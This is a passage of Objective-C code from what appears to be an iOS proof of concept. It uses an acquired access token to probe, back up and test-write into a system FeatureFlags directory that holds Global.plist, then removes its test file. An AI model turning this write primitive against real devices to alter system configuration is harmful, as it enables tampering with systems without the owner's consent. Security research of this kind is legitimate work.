    errno = 0;
    int accDir = access(kFFDir.fileSystemRepresentation, R_OK);
    info[@"dirReadable"] = @(accDir == 0);

    errno = 0;
    int stPlist = stat(kFFPlist.fileSystemRepresentation, &st);
    info[@"plistExists"] = @(stPlist == 0);
    info[@"plistSize"] = @(stPlist == 0 ? (long long)st.st_size : -1);
    info[@"plistErrno"] = @(stPlist == 0 ? 0 : errno);

    errno = 0;
    int accPlist = access(kFFPlist.fileSystemRepresentation, R_OK);
    info[@"plistReadable"] = @(accPlist == 0);
    info[@"plistAccessErrno"] = @(accPlist == 0 ? 0 : errno);

    MLog(lines, @"FF probe dirExists=%d dirReadable=%d plistExists=%d plistReadable=%d plistSize=%lld",
         [info[@"dirExists"] boolValue],
         [info[@"dirReadable"] boolValue],
         [info[@"plistExists"] boolValue],
         [info[@"plistReadable"] boolValue],
         [info[@"plistSize"] longLongValue]);

    NSData *data = [NSData dataWithContentsOfFile:kFFPlist];
    info[@"readBytes"] = @(data.length ?: 0);
    if (data.length) {
        NSError *error = nil;
        id plist = [NSPropertyListSerialization propertyListWithData:data options:NSPropertyListImmutable format:NULL error:&error];
        if ([plist isKindOfClass:NSDictionary.class]) {
            info[@"plistRootKeys"] = [(NSDictionary *)plist allKeys];
            MLog(lines, @"FF plist parsed rootKeys=%lu", (unsigned long)[(NSDictionary *)plist count]);
        } else {
            MLog(lines, @"FF plist parse failed: %@", error.localizedDescription ?: @"not dictionary");
        }
    }

    MGRelease(handle);
    BOOL ok = [info[@"dirExists"] boolValue] || [info[@"plistExists"] boolValue];
    return MGFinish(lines, info, ok);
}

NSDictionary *hd_featureflags_write_and_revert(NSString *jsonText) {
    NSMutableArray<NSString *> *lines = [NSMutableArray array];
    NSMutableDictionary<NSString *, id> *info = [NSMutableDictionary dictionary];
    if (![jsonText isKindOfClass:NSString.class] || !jsonText.length) {
        MLog(lines, @"FF json text empty");
        return MGFinish(lines, info, NO);
    }

    int64_t handle = MAAcquireTokenForTarget(kFFDir, lines, info);
    if (handle < 0) return MGFinish(lines, info, NO);

    NSData *original = [NSData dataWithContentsOfFile:kFFPlist];
    if (!original.length) {
        MLog(lines, @"FF cannot read Global.plist");
        MGRelease(handle);
        return MGFinish(lines, info, NO);
    }

    NSString *backupPath = MGBackupPathFF();
    if (![NSFileManager.defaultManager fileExistsAtPath:backupPath]) {
        BOOL saved = [original writeToFile:backupPath options:NSDataWritingAtomic error:nil];
        MLog(lines, @"FF backup original (%lu bytes) -> %@ ok=%d",
             (unsigned long)original.length, backupPath, saved);
    }

    // Tulis file uji di direktori FeatureFlags, bukan menimpa Global.plist
    NSString *testFile = [kFFDir stringByAppendingPathComponent:
                          [NSString stringWithFormat:@".ffpoc_write_%d.txt", getpid()]];
    NSData *testData = [jsonText dataUsingEncoding:NSUTF8StringEncoding];
    errno = 0;
    int fd = open(testFile.fileSystemRepresentation, O_CREAT | O_WRONLY | O_TRUNC, 0644);
    int openError = errno;
    MLog(lines, @"FF test write open fd=%d errno=%d", fd, openError);
    BOOL wrote = NO;
    if (fd >= 0) {
        wrote = MGPWriteAll(fd, testData.bytes, testData.length);
        if (wrote) fsync(fd);
        close(fd);
    }
    BOOL verified = NO;
    if (wrote) {
        NSData *readback = [NSData dataWithContentsOfFile:testFile];
        verified = [readback isEqualToData:testData];
    }
    info[@"writeTestOK"] = @(wrote && verified);
    MLog(lines, @"FF writeTest wrote=%d verified=%d", wrote, verified);

    // Hapus file uji (write-and-revert)
    errno = 0;
    int removed = unlink(testFile.fileSystemRepresentation);
    info[@"cleanupOK"] = @(removed == 0 || errno == ENOENT);
    MLog(lines, @"FF cleanup unlink=%d errno=%d", removed, errno);

    MGRelease(handle);
    return MGFinish(lines, info, wrote && verified);
}
